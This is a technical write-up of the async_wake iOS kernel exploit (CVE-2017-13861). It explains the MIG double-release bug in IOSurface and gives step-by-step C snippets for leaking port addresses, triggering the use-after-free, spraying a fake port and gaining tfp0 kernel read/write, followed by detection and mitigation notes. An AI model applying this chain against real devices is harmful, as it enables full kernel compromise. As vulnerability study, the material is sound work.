# async_wake (CVE-2017-13861)

> Ian Beer's async_wake exploit abuses a MIG ownership-rule violation in `IOSurfaceRootUserClient` external method 17 to double-release an async callback Mach port, creating a use-after-free that is converted into `tfp0` (a send right to the kernel task port) on all 64-bit iOS 11 devices.

## Mechanism

!!! note
    The root cause is a mismatch between **MIG's ownership semantics** and manual reference management in an IOKit external method.

    MIG's contract: if an external method returns `KERN_SUCCESS` the method consumed all of its arguments (MIG takes no further action); if it returns an error code, MIG assumes arguments were *not* consumed and releases them itself.

    `IOSurfaceRootUserClient::s_set_surface_notify` (external method index 17) violates this rule:

    1. It explicitly calls `IOUserClient::releaseAsyncReference64(wake_port)`, dropping one reference on the supplied async callback port.
    2. If the client has *already registered* a port with the same callback selector, the method then returns an error code.
    3. MIG sees the error and drops *another* reference on `wake_port` — one it was never supposed to own.

    Result: `wake_port` has been released **twice** from a single `io_connect_async_method` call.  The port's reference count reaches zero while the caller still holds a send right; the `ipc_port` object is freed back into `ipc_ports` zone, leaving a **dangling send right at a known address**.

    Ian Beer then uses a companion information-leak vulnerability (**CVE-2017-13865**, `proc_pidlistuptrs` OOB read) to discover the kernel addresses of live Mach ports.  With a known dangling-port address, controlled re-allocation of the freed `ipc_port` slot with a fake port structure yields an arbitrary read primitive (`pid_for_task` leaks kernel pointers), ultimately escalating to a fully fake kernel task port (`tfp0`).

## Walkthrough

Based on Ian Beer's public async_wake PoC (December 2017) and subsequent community analysis.

**Step 1 — Leak ipc_port addresses (CVE-2017-13865)**

`proc_pidlistuptrs` allocates a buffer based on kqueue entry count, but uses a computed `copysize` that can exceed the allocation when `buffersize` is not a multiple of 8:

```c
// Simplified kernel-side logic:
int count = kqueue_count(kq);
size_t alloc = (buffersize / 8) * 8;   // rounded-down
size_t copy  = count * 8;               // may exceed alloc
copyout(kq_buf, user_buf, copy);        // OOB read of kernel heap
```

By filling kalloc bins with sprayed Mach ports and then reading the uninitialized bytes, the most frequently appearing value is a kernel pointer to one of the sprayed `ipc_port` objects:

```c
// spray N ports into kalloc.4096
mach_port_t ports[SPRAY_COUNT];
for (int i = 0; i < SPRAY_COUNT; i++)
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &ports[i]);

// leak via proc_pidlistuptrs OOB read -> scan for repeated pointer
uint64_t port_addr = most_frequent_value(leak_buf, leak_size);
```

**Step 2 — Select and isolate the target port**

Choose one of the sprayed ports whose kernel address is known.  Free all other ports to reduce competing allocations:

```c
for (int i = 0; i < SPRAY_COUNT; i++) {
    if (ports[i] != target_port)
        mach_port_destroy(mach_task_self(), ports[i]);
}
```

**Step 3 — Trigger the double-release (CVE-2017-13861)**

Register the target port as the async wake port for one IOSurface notify registration, then register *the same callback selector* a second time.  The second call hits the "already registered" error path, which causes MIG to drop the extra reference:

```c
IOSurfaceRef surf = IOSurfaceCreate(...);
io_connect_t conn = /* open IOSurfaceRootUserClient */;

// First registration: succeeds, port ref count now = 1
io_connect_async_method(conn, target_port, 0, 17 /* s_set_surface_notify */,
                         /*scalar_input=*/NULL, 0, NULL, 0, NULL, NULL, 0, NULL, 0);

// Second registration: same selector -> method drops ref, then returns error
// MIG drops ref again -> port freed (ref count hits 0)
io_connect_async_method(conn, target_port, 0, 17,
                         NULL, 0, NULL, 0, NULL, NULL, 0, NULL, 0);
// target_port is now a dangling send right at known kernel address
```

**Step 4 — Reallocate freed ipc_port slot with fake port**

Force zone garbage-collection to reclaim the freed page (fill `ipc_ports` zone to ~95%):

```c
mach_port_t fillers[GC_COUNT];
for (int i = 0; i < GC_COUNT; i++)
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &fillers[i]);
```

Then free enough fillers to create holes and spray `kalloc.4096` regions containing a crafted fake `ipc_port` / fake `task` structure at the known address:

```c
// Fake port at the address of the freed target_port.
// ip_bits set to IO_BITS_ACTIVE | IKOT_TASK
// ip_kobject points to a fake task struct with
//   itk_self == 1 (makes pid_for_task leak useful data)
//   map->pmap page table fields crafted for R/W
```

**Step 5 — Build kernel R/W and acquire tfp0**

Use `pid_for_task(target_port)` repeatedly to read controlled fields from the fake task.  Walk to real kernel structures, fix up a second fake port to carry a pointer to the real `kernel_task`, and receive it via a Mach message:

```c
mach_port_t tfp0 = MACH_PORT_NULL;
task_get_special_port(target_port, TASK_KERNEL_PORT, &tfp0);
// tfp0 now has send right to kernel task port
```

Verification:

```
[async_wake] info: kernel base: 0xfffffff00a000000
[async_wake] info: got tfp0: 503
[async_wake] success: kernel task port acquired
```

**Step 6 — Kernel R/W via tfp0**

```c
// Read 8 bytes from kernel address
uint64_t val;
mach_vm_read_overwrite(tfp0, kern_addr, 8, (vm_address_t)&val, &out_sz);

// Write 8 bytes to kernel address
uint64_t patch = new_value;
mach_vm_write(tfp0, kern_addr, (vm_offset_t)&patch, 8);
```

## Detection

- Sandbox audit logs: `io_connect_async_method` calls to `IOSurfaceRootUserClient` with selector 17 repeated from a sandboxed process.
- Kernel telemetry: reference-count underflow on an `ipc_port` (zone poisoning will panic rather than silently corrupt on patched builds).
- `proc_pidlistuptrs` with a `buffersize` not divisible by 8 from an untrusted process.

## Mitigation

- **Patched in iOS 11.2 / macOS 10.13.2** (December 2017) — `s_set_surface_notify` now correctly avoids consuming the port reference before returning an error.
- General fix pattern: external methods that may return errors must not drop references on arguments they were given under MIG semantics; or they must return `KERN_SUCCESS` and perform their own cleanup.
- **Zone poisoning** (enabled by default on later iOS builds): freed zone elements are overwritten with a sentinel pattern, causing a kernel panic if a dangling pointer is dereferenced rather than allowing silent exploitation.

## References

- [Exploit-DB 43320 — Apple macOS/iOS: Kernel Double Free due to IOSurfaceRootUserClient not Respecting MIG Ownership Rules](https://www.exploit-db.com/exploits/43320)
- [GitHub benjibobs/async_wake — iOS 11.1.2 kernel exploit PoC by @i41nbeer](https://github.com/benjibobs/async_wake)
- [A survey of recent iOS kernel exploits — Project Zero (2020)](https://projectzero.google/2020/06/a-survey-of-recent-ios-kernel-exploits.html)
- [newosxbook.com QiLin PDF — async_wake / v0rtex analysis](https://newosxbook.com/QiLin/qilin.pdf)
